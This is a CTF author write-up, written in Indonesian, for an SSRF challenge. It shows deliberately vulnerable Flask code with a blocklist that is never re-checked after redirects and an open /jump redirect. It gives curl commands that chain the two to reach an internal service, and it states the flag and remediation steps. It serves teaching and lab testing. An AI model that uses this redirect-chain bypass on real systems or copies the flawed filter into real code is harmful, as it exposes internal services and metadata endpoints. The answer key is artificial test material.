# AUTHOR_WRITEUP — The Proxy (Challenge 11)

## 1. Challenge Overview

Aplikasi link-preview (`POST /fetch`) mengambil URL server-side dengan `requests.get(allow_redirects=True)`.
Ada service internal `internal:5001` (hanya di docker network `owl11`, tidak di-expose ke host) yang menyimpan flag di `/admin/flag`.
Aplikasi juga punya open redirect `/jump?to=<url>`.

## 2. Intended Vulnerability

SSRF filter bypass via redirect chain. Blocklist substring (`internal`, `127.0.0.1`, `localhost`, `169.254`, `metadata`, …)
hanya diterapkan pada URL awal, tidak pernah divalidasi ulang setelah redirect diikuti.

## 3. Vulnerable Code

`src/web/app.py:/fetch`:

```python
lowered = url.lower()
for b in BLOCKED:
    if b in lowered:
        return ... "Blocked host" ..., 400
resp = requests.get(url, timeout=4, allow_redirects=True)  # redirects NOT re-checked
```

`src/web/app.py:/jump`:

```python
@app.route("/jump")
def jump():
    to = request.args.get("to", "")
    ...
    return redirect(to, code=302)
```

## 4. Why it is Vulnerable

- Direct SSRF (`url=http://internal:5001/...`) diblokir (mengandung `internal`).
- Tapi `/jump?to=http://internal:5001/admin/flag` lolos filter karena string-nya tidak mengandung kata yang diblokir
  (hostname-nya adalah `web`, bukan `internal`).
- `requests` mengikuti redirect 302 ke `http://internal:5001/admin/flag` tanpa pemeriksaan ulang → SSRF tercapai.

## 5. Recon

1. `GET /` → form preview + dokumentasi relay link `/jump?to=...`.
2. `POST /fetch url=http://internal:5001/status` → `Blocked host: internal` (filter terungkap).
3. `GET /jump?to=https://example.com` → 302 (open redirect terkonfirmasi).

## 6. Intended Exploitation

```bash
# 1. direct blocked (recon filter)
curl -s -X POST -d "url=http://internal:5001/status" http://localhost:8011/fetch | grep -i block

# 2. bypass via relay (URL-encode target)
curl -s -X POST --data-urlencode "url=http://web:5000/jump?to=http://internal:5001/status" \
  http://localhost:8011/fetch | grep -o "owl-internal"

# 3. flag
curl -s -X POST --data-urlencode "url=http://web:5000/jump?to=http://internal:5001/admin/flag" \
  http://localhost:8011/fetch | grep -o "OWL{[^}]*}"
# → OWL{ssrf_r3d1r3ct_ch41n_pr0xy_pwn3d_11a7c2}
```

Catatan: hostname `web` resolve ke container web itu sendiri via docker DNS; `/jump` me-redirect ke `internal:5001`.
Alternatif: gunakan `http://127.0.0.1:8011/jump?...` (host port) — tidak perlu, `http://web:5000/jump` cukup dari dalam container.

## 7. Flag Location

`/app/flag.txt` di container `internal`, disajikan di `GET /admin/flag` (JSON).
Flag: `OWL{ssrf_r3d1r3ct_ch41n_pr0xy_pwn3d_11a7c2}`. Service internal tidak punya port mapping ke host.

## 8. Expected Result

Peserta memahami filter → menemukan open redirect → merangkai preview→relay→internal → enumerate `/status` → `/admin/flag`.

## 9. Difficulty Reasoning

Medium+: bukan SSRF tempel-langsung (itu challenge 08). Butuh dua langkah reasoning:
(1) menyadari filter hanya cek input awal, (2) menemukan `/jump` sebagai alat redirect.
Satu teknik bypass saja (redirect), tidak digabung dengan trik lain.

## 10. Remediation

- Validasi ulang URL final setelah semua redirect (atau `allow_redirects=False` + validasi manual tiap hop).
- Blocklist → denylist berbasis IP resolve: `socket.gethostbyname` + tolak private/loopback/metadata range.
- Hapus open redirect atau kunci ke allowlist domain.
